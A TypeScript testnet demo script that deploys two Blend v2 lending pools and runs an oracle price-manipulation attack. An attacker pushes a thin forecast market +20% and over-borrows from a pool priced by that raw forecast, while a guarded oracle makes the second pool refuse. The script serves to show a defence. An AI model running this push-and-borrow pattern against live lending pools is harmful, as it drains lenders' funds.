// `npm run demo:attack:blend`: attack two real Blend v2 pools with one forecast push, on testnet.
//
// Same Blend code, same reserves, same collateral, two oracles:
//   - pool "raw": priced by the raw forecast (Weekend Bell's lastprice, through a thin SEP-40 adapter,
//     contracts/demo-raw-oracle), the "price from a thin market" design the YieldBlox pool was drained through;
//   - pool "guarded": priced by a demo Weekend Guard v2.2 (contracts/weekend-guard, dist/wb_weekend_guard_v2_2.wasm)
//     with the cost-of-corruption check on: a weekend step is stored only if moving the forecast that far costs
//     more than the step could extract from this pool (supply cap x price x LTV x step).
// The attacker posts the same stock collateral in both, pushes the forecast +20% and borrows the maximum. Blend's
// own health check (Error #1205 InvalidHf) is what refuses in the guarded pool.
//
// Blend: the pool, pool factory, backstop and emitter are deployed from the Wasm hashes Blend uploaded to testnet
// (the method of contracts/weekend-guard/scripts/blend-pool.sh; docs in contracts/weekend-guard/BLEND.md), with our
// own test BLND, test USDC, comet LP and backstop. Prices are SYNTHETIC (a local test key, checked by the MOCK
// verifier). Fresh friendbot accounts; nothing here touches a live instance (v3 bell, Guard v1/v2.1, the Blend pool
// CDSZ2MMA...). Testnet only, test tokens only.
//
//   npm run demo:attack:blend                  b = 300 USDC (the weekend-2 depth), push +20%
//   npm run demo:attack:blend -- --b 1000 --push 2000 --twap 60
import { createHash, randomBytes } from "node:crypto";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { parseArgs } from "node:util";
import { Address, Asset, Keypair, Operation, StrKey, hash, nativeToScVal, xdr } from "@stellar/stellar-sdk";
import { CONTRACT_DIR, DEMO_DIR, HORIZON_URL, NETWORK_PASSPHRASE, ROOT } from "../keeper/src/config.ts";
import { priorBps } from "../keeper/src/prior.ts";
import {
  ContractCallError, classicTx, errMsg, friendbot, invoke, latestLedgerCloseTime, simulateRaw, submitOp, sv, txLog, view,
} from "../keeper/src/soroban.ts";
import { SYNTHETIC_BANNER, SYNTHETIC_FEED_ID, TestSigner, syntheticMessage } from "../keeper/src/synthetic.ts";
import { WeekendBell } from "../keeper/src/wb.ts";
import { deployWasm, sleep, toBase, usdc } from "../keeper/src/util.ts";
import { demoClosure } from "../keeper/src/commands/attack.ts";

// Blend v2 code on testnet (blend-capital/blend-utils testnet.contracts.json), as in scripts/blend-pool.sh.
export const BLEND = {
  pool: "a41fc53d6753b6c04eb15b021c55052366a4c8e0e21bc72700f461264ec1350e",
  poolFactory: "31328050548831f63d2b72e37bcfd0bb7371b7907135755dbe09ed434d755ca9",
  backstop: "c1f4502a757e25c611f5a159bc1ab0eef64085adac6c68123dca66e87faffbc2",
  emitter: "438a5528cff17ede6fe515f095c43c5f15727af17d006971485e52462e7e7b89",
  cometFactory: "CDX2TKELFKHP2MWISDCXWWZ73CL7F57GHYRJAWJWNOTLNJNNM7XLT4JY",
};
/** Blend PoolError codes this demo can hit (pool/src/errors.rs). */
export const BLEND_ERRORS: Record<number, string> = {
  1205: "InvalidHf", 1206: "InvalidPoolStatus", 1207: "InvalidUtilRate", 1210: "InvalidPrice", 1220: "ExceededSupplyCap",
};
/** Weekend Guard error codes (contracts/weekend-guard/src/errors.rs). */
export const GUARD_ERRORS: Record<number, string> = {
  9: "NotWeekend", 10: "NoReference", 11: "TooSoon", 12: "MarkUnavailable", 13: "BadConfig", 14: "MarkBeforeWindow",
  15: "Unaffordable", 16: "NoMarketCost",
};
/** Request types of Blend's `submit`. */
const SUPPLY = 0, SUPPLY_COLLATERAL = 2, BORROW = 4;

/** The pools' reserves: the stock at 90% collateral factor, test USDC at 95% liability factor: LTV 85.5%. */
export const STOCK_C = 9_000_000, USDC_L = 9_500_000;
export const LTV_BPS = 8_550;
/** Supply cap of the stock reserve (whole tokens): what the pool "secures". */
export const SUPPLY_CAP = 1_000;
/** Wide outer ranges (as demo:attack), so a +20% push is reachable. */
export const EDGES = [-2000, -600, -400, -250, -150, -50, 50, 150, 250, 400, 600, 2000];

/** Blend's borrow limit for `collateral` base units of a 7-decimal stock at `price` (7 decimals), base units. */
export function borrowLimit(collateral: bigint, price: bigint) {
  return (collateral * price / 10_000_000n) * BigInt(STOCK_C) / 10_000_000n * BigInt(USDC_L) / 10_000_000n;
}

const link = (kind: string, id: string) => `https://stellar.expert/explorer/testnet/${kind}/${id}`;
const px = (p?: bigint | null) => (p === undefined || p === null ? "none" : `$${(Number(p) / 1e7).toFixed(2)}`);
const big = (v: unknown) => BigInt(v as bigint);
const struct = (fields: Record<string, xdr.ScVal>) => xdr.ScVal.scvMap(Object.keys(fields).sort()
  .map((k) => new xdr.ScMapEntry({ key: sv.sym(k), val: fields[k] })));
const variant = (name: string, ...v: xdr.ScVal[]) => xdr.ScVal.scvVec([sv.sym(name), ...v]);
const str = (s: string) => nativeToScVal(s, { type: "string" });
const codeOf = (e: unknown) => (e instanceof ContractCallError && e.code !== undefined ? e.code : Number(errMsg(e).match(/#(\d+)/)?.[1] ?? 0));

function wasmAt(path: string) {
  const wasm = readFileSync(path);
  const want = readFileSync(`${path}.sha256`, "utf8").trim().split(/\s+/)[0];
  const h = createHash("sha256").update(wasm).digest();
  if (h.toString("hex") !== want) throw new Error(`${path}: sha256 mismatch`);
  return { wasm, hash: h };
}

/** The address `deployer` gets for a contract deployed with `salt` (to wire the backstop before it exists). */
function contractAddress(deployer: string, salt: Buffer) {
  const preimage = xdr.HashIdPreimage.envelopeTypeContractId(new xdr.HashIdPreimageContractId({
    networkId: hash(Buffer.from(NETWORK_PASSPHRASE)),
    contractIdPreimage: xdr.ContractIdPreimage.contractIdPreimageFromAddress(new xdr.ContractIdPreimageFromAddress({
      address: new Address(deployer).toScAddress(), salt,
    })),
  }));
  return StrKey.encodeContract(hash(preimage.toXDR()));
}

export async function main(argv = process.argv.slice(2)) {
  const { values } = parseArgs({ args: argv, options: {
    push: { type: "string", default: "2000" }, // forecast push, bps
    b: { type: "string", default: "300" },     // market depth, USDC (weekend 2: 300)
    twap: { type: "string", default: "60" },   // guard mark_twap, s (live: 300; 60 is the shortest allowed)
    collateral: { type: "string", default: "100" }, // stock the attacker posts in each pool
  } });
  const pushBps = Number(values.push), b = Number(values.b), twap = Number(values.twap), coll = toBase(values.collateral);
  const t0 = Date.now();
  const step = (m: string) => console.log(`\n[${((Date.now() - t0) / 1000).toFixed(0).padStart(4)}s] ${m}`);
  const label = (l: string) => { txLog[txLog.length - 1].label = l; return txLog[txLog.length - 1].hash; };
  console.log(`\n${"!".repeat(78)}\n!!  ${`${SYNTHETIC_BANNER}: prices are fake, signed by a local test key and`.padEnd(72)}!!\n!!  ${"checked by a MOCK verifier. Testnet only; fresh throwaway accounts.".padEnd(72)}!!\n${"!".repeat(78)}`);

  // ---- 1. accounts and test tokens ----
  step("funding fresh friendbot accounts (admin, lender, attacker, 3 x spare XLM for rent)");
  const admin = Keypair.random(), lender = Keypair.random(), attacker = Keypair.random();
  const spares = [Keypair.random(), Keypair.random(), Keypair.random()];
  await Promise.all([admin, lender, attacker, ...spares].map((k) => friendbot(k.publicKey())));
  for (const s of spares) await classicTx(s, [Operation.accountMerge({ destination: admin.publicKey() })], "merge spare XLM");
  const A = admin.publicKey();
  const usdcAsset = new Asset("USDC", A), stockAsset = new Asset("wbSYN", A), blndAsset = new Asset("BLND", A);
  const [usdcSac, stockSac, blnd] = [usdcAsset, stockAsset, blndAsset].map((a) => a.contractId(NETWORK_PASSPHRASE));
  step("test USDC, test stock wbSYN and test BLND (classic assets issued by the admin) and their Stellar Asset Contracts");
  for (const a of [usdcAsset, stockAsset, blndAsset]) await submitOp(Operation.createStellarAssetContract({ asset: a }), admin, `deploy ${a.code} SAC`);
  await classicTx(lender, [Operation.changeTrust({ asset: usdcAsset })], "lender trustline");
  await classicTx(attacker, [Operation.changeTrust({ asset: usdcAsset }), Operation.changeTrust({ asset: stockAsset })], "attacker trustlines");
  await classicTx(admin, [
    Operation.payment({ destination: lender.publicKey(), asset: usdcAsset, amount: "50000" }),
    Operation.payment({ destination: attacker.publicKey(), asset: usdcAsset, amount: "20000" }),
    Operation.payment({ destination: attacker.publicKey(), asset: stockAsset, amount: String(Number(values.collateral) * 2) }),
  ], "fund lender and attacker");
  console.log(`  USDC ${usdcSac}\n  wbSYN ${stockSac}\n  BLND ${blnd}`);

  // ---- 2. forecast market, raw adapter, guard ----
  const signer = new TestSigner();
  step("MOCK verifier, Weekend Bell v3 (committed build), the raw-forecast adapter and Weekend Guard v2.2");
  const mv = wasmAt(join(ROOT, "contracts", "mock-verifier", "dist", "wb_mock_verifier.wasm"));
  const verifier = (await deployWasm(admin, mv.wasm, mv.hash, "mock verifier", [xdr.ScVal.scvBytes(signer.publicKey)])).contractId;
  const wbw = wasmAt(join(CONTRACT_DIR, "dist", "weekend_bell.wasm"));
  const bellId = (await deployWasm(admin, wbw.wasm, wbw.hash, "weekend_bell", [sv.addr(A), sv.addr(usdcSac), sv.addr(verifier)])).contractId;
  const bell = new WeekendBell(bellId);
  const SYM = "SYN";
  await bell.setFeed(admin, SYM, SYNTHETIC_FEED_ID);
  await invoke(bellId, "map_asset", [sv.addr(stockSac), sv.sym(SYM)], admin);
  const rw = wasmAt(join(ROOT, "contracts", "demo-raw-oracle", "dist", "wb_demo_raw_oracle.wasm"));
  const raw = (await deployWasm(admin, rw.wasm, rw.hash, "raw forecast oracle", [sv.addr(bellId), sv.addr(usdcSac)])).contractId;
  const config = struct({
    max_age: sv.u64(30), mark_max_age: sv.u64(3_600), ref_max_age: sv.u64(4 * 86_400),
    band_bps: sv.u32(1_000), policy: variant("Refuse"), max_move_bps: sv.u32(300), min_interval: sv.u64(twap),
    fri_close: sv.u64(20 * 3_600), mon_open: sv.u64(14 * 3_600 + 1_800), min_publishers: sv.u32(3), resolution: sv.u32(300),
  });
  const gw = wasmAt(join(ROOT, "contracts", "weekend-guard", "dist", "wb_weekend_guard_v2_2.wasm"));
  const guard = (await deployWasm(admin, gw.wasm, gw.hash, "weekend guard v2.2", [sv.addr(A), sv.addr(verifier), sv.addr(bellId), config])).contractId;
  await invoke(guard, "set_asset", [sv.addr(stockSac), struct({ feed_id: sv.u32(SYNTHETIC_FEED_ID), mark_asset: variant("Other", sv.sym(SYM)) })], admin);
  await invoke(guard, "set_fixed_price", [sv.addr(usdcSac), sv.i128(10_000_000n)], admin);
  await invoke(guard, "set_mode", [variant("Hold")], admin);
  await invoke(guard, "set_mark_twap", [sv.u64(twap)], admin);
  const closure = demoClosure(await latestLedgerCloseTime());
  await invoke(guard, "set_closures", [xdr.ScVal.scvVec([struct({ start: sv.u64(closure.start), end: sv.u64(closure.end) })])], admin);
  label("guard set_closures (closure now, 2 h)");
  const secured = BigInt(SUPPLY_CAP) * 100n * 10_000_000n; // the stock reserve's supply cap x Friday's $100
  const cocCfg = (s: bigint) => struct({ symbol: sv.sym(SYM), secured: sv.i128(s), ltv_bps: sv.u32(LTV_BPS), safety_bps: sv.u32(10_000) });
  await invoke(guard, "set_coc", [sv.addr(stockSac), cocCfg(secured)], admin); // Option::Some(x) is encoded as x
  label("guard set_coc ($100k secured, LTV 85.5%, 1x)");
  console.log(`  Weekend Bell ${bellId}\n  raw forecast oracle ${raw}\n  Weekend Guard v2.2 ${guard} (code ${gw.hash.toString("hex").slice(0, 12)}…, mark_twap ${twap} s, Hold, closure now)`);

  // ---- 3. Blend: comet LP, emitter, factory, backstop, two pools ----
  step("Blend v2 from Blend's own testnet Wasm: BLND:USDC comet LP, emitter, pool factory, backstop, two pools");
  const cometSalt = randomBytes(32);
  const comet = String((await invoke(BLEND.cometFactory, "new_c_pool", [
    sv.bytes(cometSalt), sv.addr(A), xdr.ScVal.scvVec([sv.addr(blnd), sv.addr(usdcSac)]), sv.vecI128([8_000_000n, 2_000_000n]),
    sv.vecI128([20_000_000_000_000n, 1_000_000_000n]), sv.i128(30_000n),
  ], admin)).value);
  label("comet new_c_pool (2M BLND : 100 USDC)");
  const bsalt = randomBytes(32);
  const backstop = contractAddress(A, bsalt);
  const byHash = async (hex: string, what: string, args: xdr.ScVal[], salt = randomBytes(32)) => String((await submitOp(Operation.createCustomContract({
    address: new Address(A), wasmHash: Buffer.from(hex, "hex"), salt, constructorArgs: args,
  }), admin, `deploy Blend ${what}`)).value);
  const emitter = await byHash(BLEND.emitter, "emitter", []);
  await invoke(emitter, "initialize", [sv.addr(blnd), sv.addr(backstop), sv.addr(comet)], admin);
  label("emitter initialize");
  const factory = await byHash(BLEND.poolFactory, "pool factory", [struct({
    backstop: sv.addr(backstop), blnd_id: sv.addr(blnd), pool_hash: xdr.ScVal.scvBytes(Buffer.from(BLEND.pool, "hex")),
  })]);
  const bs = await byHash(BLEND.backstop, "backstop", [
    sv.addr(comet), sv.addr(emitter), sv.addr(blnd), sv.addr(usdcSac), sv.addr(factory), xdr.ScVal.scvVec([]),
  ], bsalt);
  if (bs !== backstop) throw new Error(`backstop address ${bs} != precomputed ${backstop}`);
  const reserve = (index: number, c: number, l: number, cap: bigint) => struct({
    index: sv.u32(index), decimals: sv.u32(7), c_factor: sv.u32(c), l_factor: sv.u32(l), util: sv.u32(5_000_000),
    max_util: sv.u32(9_500_000), r_base: sv.u32(10_000), r_one: sv.u32(500_000), r_two: sv.u32(2_000_000),
    r_three: sv.u32(10_000_000), reactivity: sv.u32(100), supply_cap: sv.i128(cap), enabled: sv.bool(true),
  });
  const lp = big(await view(comet, "balance", sv.addr(A)));
  const pools: Record<"raw" | "guarded", string> = { raw: "", guarded: "" };
  for (const [name, oracle] of [["raw", raw], ["guarded", guard]] as const) {
    const pool = String((await invoke(factory, "deploy", [
      sv.addr(A), str(`WB ${name}`), sv.bytes(randomBytes(32)), sv.addr(oracle), sv.u32(1_000_000), sv.u32(4), sv.i128(0n),
    ], admin)).value);
    label(`factory deploy pool "${name}"`);
    await invoke(pool, "queue_set_reserve", [sv.addr(stockSac), reserve(0, STOCK_C, 7_000_000, toBase(SUPPLY_CAP))], admin);
    await invoke(pool, "set_reserve", [sv.addr(stockSac)], admin);
    await invoke(pool, "queue_set_reserve", [sv.addr(usdcSac), reserve(1, 9_500_000, USDC_L, (1n << 126n))], admin);
    await invoke(pool, "set_reserve", [sv.addr(usdcSac)], admin);
    await invoke(backstop, "deposit", [sv.addr(A), sv.addr(pool), sv.i128(lp / 2n)], admin);
    label(`backstop deposit for "${name}"`);
    await invoke(pool, "set_status", [sv.u32(0)], admin);
    label(`pool "${name}" set_status 0 (active)`);
    pools[name] = pool;
    console.log(`  pool "${name}" ${pool} (oracle ${oracle === raw ? "raw forecast" : "Weekend Guard v2.2"})`);
  }

  // ---- 4. Friday reference, forecast market, lending ----
  step("Friday reference $100.00 (synthetic signed message) -> guard.refresh, and a forecast market");
  const nowUs = BigInt(Date.now()) * 1000n, refTs = nowUs - (nowUs % 200_000n);
  const ref = syntheticMessage(signer, refTs, 100, "regular");
  await invoke(guard, "refresh", [sv.bytes(ref)], admin);
  const closeTs = BigInt(Math.floor(Date.now() / 1000) + 2 * 3600);
  const cr = await bell.createMarket({
    funder: admin, admin, symbol: SYM, feedId: SYNTHETIC_FEED_ID, refPayloadHex: ref, refTsUs: refTs,
    openTsUs: (closeTs + 3600n) * 1_000_000n, closeTs, b: toBase(b), feeBps: 100, edges: EDGES, prior: priorBps(0, 150, EDGES), replay: false,
  });
  const created = Date.now();
  const market = Number(cr.value);
  const stockAssetSv = variant("Stellar", sv.addr(stockSac));
  const lastRaw = async () => big((await view<{ price: bigint }>(raw, "lastprice", stockAssetSv)).price);
  console.log(`  market ${market}, depth b = ${b} USDC, forecast ${px(await lastRaw())}`);

  const submit = (who: Keypair, pool: string, reqs: [string, bigint, number][]) => invoke(pool, "submit", [
    sv.addr(who.publicKey()), sv.addr(who.publicKey()), sv.addr(who.publicKey()),
    xdr.ScVal.scvVec(reqs.map(([a, amount, t]) => struct({ address: sv.addr(a), amount: sv.i128(amount), request_type: sv.u32(t) }))),
  ], who);
  const trySubmit = async (who: Keypair, pool: string, reqs: [string, bigint, number][]) => {
    try {
      await simulateRaw(pool, "submit", [sv.addr(who.publicKey()), sv.addr(who.publicKey()), sv.addr(who.publicKey()),
        xdr.ScVal.scvVec(reqs.map(([a, amount, t]) => struct({ address: sv.addr(a), amount: sv.i128(amount), request_type: sv.u32(t) })))], who.publicKey());
      return "accepted (simulation)";
    } catch (e) { const c = codeOf(e); return `refused by Blend: Error(Contract, #${c}) ${BLEND_ERRORS[c] ?? ""}`.trim(); }
  };
  step(`lender supplies 20,000 USDC to each pool; attacker posts ${values.collateral} wbSYN ($${Number(values.collateral) * 100} at Friday's price) as collateral in each`);
  for (const name of ["raw", "guarded"] as const) {
    await submit(lender, pools[name], [[usdcSac, toBase(20_000), SUPPLY]]);
    label(`lender supply 20,000 USDC "${name}"`);
    await submit(attacker, pools[name], [[stockSac, coll, SUPPLY_COLLATERAL]]);
    label(`attacker collateral ${values.collateral} wbSYN "${name}"`);
  }
  const honestLimit = borrowLimit(coll, 1_000_000_000n);
  console.log(`  honest borrow limit in both pools: ${values.collateral} x $100 x 0.90 x 0.95 = ${usdc(honestLimit)} USDC`);

  // ---- 5. the check before any push ----
  const waitFirst = created + (twap + 10) * 1000 - Date.now();
  step(`waiting ${Math.ceil(Math.max(0, waitFirst) / 1000)} s so the market's first forecast covers the guard's ${twap} s average`);
  await sleep(Math.max(0, waitFirst));
  type Q = { market_id: number; step_bps: number; cost: bigint; required: bigint; capacity: bigint; ok: boolean };
  const cocQuote = async () => { const q = await view<Q>(guard, "coc_quote", sv.addr(stockSac)); return { ...q, cost: big(q.cost), required: big(q.required), capacity: big(q.capacity) }; };
  const q0 = await cocQuote();
  console.log(`  guard coc_quote: moving the forecast one 3% step costs ${usdc(q0.cost)} USDC of capital;
  one step could move ${usdc(q0.required)} USDC of borrowing against this pool ($100k secured x 85.5% x 3%);
  capacity(wbSYN) = ${usdc(q0.capacity)} USDC: the most borrowing this forecast can back right now. ok = ${q0.ok}`);
  const tryRefresh = async () => {
    try { await simulateRaw(guard, "refresh_mark", [sv.addr(stockSac)], A); return "accepted (simulation)"; }
    catch (e) { const c = codeOf(e); return `Error(Contract, #${c}) ${GUARD_ERRORS[c] ?? ""}`.trim(); }
  };
  console.log(`  refresh_mark (honest forecast, no push yet): ${await tryRefresh()}`);
  const guardQuote = async () => {
    const [v, p] = await view<[unknown, { price: bigint; timestamp: bigint } | null]>(guard, "quote", stockAssetSv);
    return { verdict: Array.isArray(v) ? String(v[0]) : String(v), price: p ? big(p.price) : undefined };
  };
  const g0 = await guardQuote();
  console.log(`  guard serves ${g0.verdict} ${px(g0.price)} (Friday's close, its true timestamp; Blend accepts prices up to 24 h old)`);

  // ---- 6. the push ----
  const mc = await view<{ bucket: number; shares: bigint; cost: bigint }>(bellId, "mark_cost", sv.u32(market), sv.i32(pushBps));
  const shares = Array<bigint>(EDGES.length + 1).fill(0n);
  shares[Number(mc.bucket)] = big(mc.shares);
  const bal = async () => big(await view(usdcSac, "balance", sv.addr(attacker.publicKey())));
  const balBefore = await bal();
  step(`attacker buys the top range to push the forecast +${pushBps / 100}%: ${usdc(big(mc.cost))} USDC with fee, and holds it`);
  await bell.buy(attacker, market, shares, (big(mc.cost) * 101n) / 100n + 1n);
  const pushTx = label("attacker push (buy top range)");
  const pushedAt = Date.now();
  const pushed = await lastRaw();
  console.log(`  tx ${pushTx}\n  raw forecast now ${px(pushed)} (Weekend Bell lastprice, served as-is by the raw adapter)`);

  // ---- 7. raw pool: lends against the pushed price ----
  const rawLimit = borrowLimit(coll, pushed);
  const rawBorrow = rawLimit / 10_000_000n * 10_000_000n - 10_000_000n; // whole USDC, 1 under the limit
  step(`pool "raw": borrow ${usdc(rawBorrow)} USDC (limit at ${px(pushed)}: ${usdc(rawLimit)})`);
  await submit(attacker, pools.raw, [[usdcSac, rawBorrow, BORROW]]);
  const rawBorrowTx = label(`attacker borrow ${usdc(rawBorrow)} USDC "raw"`);
  console.log(`  LENT: tx ${rawBorrowTx}\n  ${usdc(rawBorrow)} USDC out against ${values.collateral} wbSYN worth $${(Number(coll) / 1e7 * 100).toLocaleString("en-US")} at the last real price`);

  // ---- 8. guarded pool: the push is held for the whole average, the guard refuses the step, Blend refuses ----
  const wait = pushedAt + (twap + 8) * 1000 - Date.now();
  step(`holding the push ${Math.ceil(Math.max(0, wait) / 1000)} s so it fills the guard's whole ${twap} s average (a same-transaction push has no weight)`);
  await sleep(Math.max(0, wait));
  const q1 = await cocQuote();
  console.log(`  coc_quote now: cost of one step ${usdc(q1.cost)} USDC < ${usdc(q1.required)} at stake -> ok = ${q1.ok}; capacity ${usdc(q1.capacity)} USDC`);
  const refused = await tryRefresh();
  console.log(`  refresh_mark: ${refused}  (nothing stored)`);
  const g1 = await guardQuote();
  console.log(`  guard serves ${g1.verdict} ${px(g1.price)}`);
  step(`pool "guarded": borrow the same ${usdc(rawBorrow)} USDC`);
  const guardedPushed = await trySubmit(attacker, pools.guarded, [[usdcSac, rawBorrow, BORROW]]);
  console.log(`  ${guardedPushed}`);
  const guardedBorrow = honestLimit / 10_000_000n * 10_000_000n - 10_000_000n;
  await submit(attacker, pools.guarded, [[usdcSac, guardedBorrow, BORROW]]);
  const guardedBorrowTx = label(`attacker borrow ${usdc(guardedBorrow)} USDC "guarded"`);
  console.log(`  the honest limit still works: borrowed ${usdc(guardedBorrow)} USDC (tx ${guardedBorrowTx})`);

  // ---- 9. the same step for a lender within capacity ----
  const small = q1.capacity * 10_000n / BigInt(LTV_BPS);
  step(`same forecast, a lender within capacity: set_coc secured ${usdc(small)} (x 85.5% = capacity ${usdc(q1.capacity)})`);
  await invoke(guard, "set_coc", [sv.addr(stockSac), cocCfg(small)], admin);
  label("guard set_coc (secured = capacity / LTV)");
  const acc = await invoke<{ price: bigint }>(guard, "refresh_mark", [sv.addr(stockSac)], admin);
  const accTx = label("guard refresh_mark (accepted, capped +3%)");
  const g2 = await guardQuote();
  console.log(`  refresh_mark accepted: stored ${px(big(acc.value.price))}, capped at one 3% step (tx ${accTx}); guard serves ${g2.verdict} ${px(g2.price)}`);
  console.log(`  pool "guarded", borrow ${usdc(rawBorrow)} again: ${await trySubmit(attacker, pools.guarded, [[usdcSac, rawBorrow - guardedBorrow, BORROW]])}`);

  // ---- 10. unwind ----
  step("attacker sells the push back");
  await bell.sell(attacker, market, shares, 0n);
  label("attacker sells the push back");
  const netPush = balBefore - (await bal()) + rawBorrow + guardedBorrow;
  const after = await lastRaw();
  const pos = await view<{ liabilities: Record<string, bigint> }>(pools.raw, "get_positions", sv.addr(attacker.publicKey()));
  const debt = big(Object.values(pos.liabilities)[0] ?? 0n);

  // ---- summary + Horizon check ----
  step("done");
  const ok = guardedPushed.includes("#1205") && refused.includes("#15") && rawBorrow > honestLimit;
  console.log(`
  Same Blend code, same reserves, same ${values.collateral} wbSYN ($${(Number(coll) / 1e7 * 100).toLocaleString("en-US")}) of collateral, one +${pushBps / 100}% push (${px(pushed)}):
    pool "raw"     (raw forecast)       lent ${usdc(rawBorrow)} USDC: more than the collateral's honest limit (${usdc(honestLimit)})
    pool "guarded" (Weekend Guard v2.2) refused ${usdc(rawBorrow)} with Blend's own #1205; lent ${usdc(guardedBorrow)} at the real price
  The guard refused the step (#15 Unaffordable): moving this forecast 3% costs ${usdc(q1.cost)} USDC, less than the ${usdc(q1.required)}
  a step could move against a $100k pool. capacity(wbSYN) = ${usdc(q1.capacity)} USDC.
  After the attacker sold back, the forecast is ${px(after)}; the raw pool still holds ${usdc(debt)} USDC of debt on that collateral.
  The push cost the attacker ${usdc(netPush)} USDC net (fees), and it was held in the open for ${twap} s.
  ${ok ? "RESULT: the raw pool lent against the pushed price; the guarded pool refused it by Blend's own code." : "RESULT: unexpected, see above."}`);
  if (!ok) process.exitCode = 1;

  console.log("\n  contracts");
  const contracts: Record<string, string> = {
    "Blend pool raw": pools.raw, "Blend pool guarded": pools.guarded, "Weekend Guard v2.2": guard, "raw forecast oracle": raw,
    "Weekend Bell": bellId, "Blend backstop": backstop, "Blend pool factory": factory, "Blend emitter": emitter, "comet LP": comet,
    "mock verifier (MOCK)": verifier, "USDC (test)": usdcSac, "wbSYN (test)": stockSac, "BLND (test)": blnd,
  };
  for (const [k, v] of Object.entries(contracts)) console.log(`    ${k.padEnd(22)} ${link("contract", v)}`);
  console.log("  transactions (checked on Horizon)");
  let bad = 0;
  for (const t of txLog) {
    let status: string;
    try {
      const r = await fetch(`${HORIZON_URL}/transactions/${t.hash}`);
      status = r.ok ? ((await r.json()) as { successful: boolean }).successful ? "ok" : "FAILED" : `HTTP ${r.status}`;
    } catch (e) { status = errMsg(e).slice(0, 30); }
    if (status !== "ok") bad++;
    console.log(`    ${status.padEnd(4)} ${t.label.padEnd(44)} ${link("tx", t.hash)}`);
  }
  console.log(`  Horizon: ${txLog.length - bad}/${txLog.length} transactions found and successful.`);
  mkdirSync(DEMO_DIR, { recursive: true });
  const out = join(DEMO_DIR, "attack-blend.json");
  writeFileSync(out, JSON.stringify({
    ranAt: new Date().toISOString(), b, pushBps, twap, collateral: values.collateral, contracts, txs: txLog,
    numbers: {
      pushed: String(pushed), rawBorrow: String(rawBorrow), honestLimit: String(honestLimit), guardedBorrow: String(guardedBorrow),
      costOneStep: String(q1.cost), required: String(q1.required), capacity: String(q1.capacity), netPushCost: String(netPush),
      guardedPushed, refused,
    },
  }, null, 2));
  console.log(`\n  ${SYNTHETIC_BANNER}. Total ${((Date.now() - t0) / 1000).toFixed(0)} s. Written ${out}`);
}

main().catch((e) => { console.error(errMsg(e)); process.exit(1); });
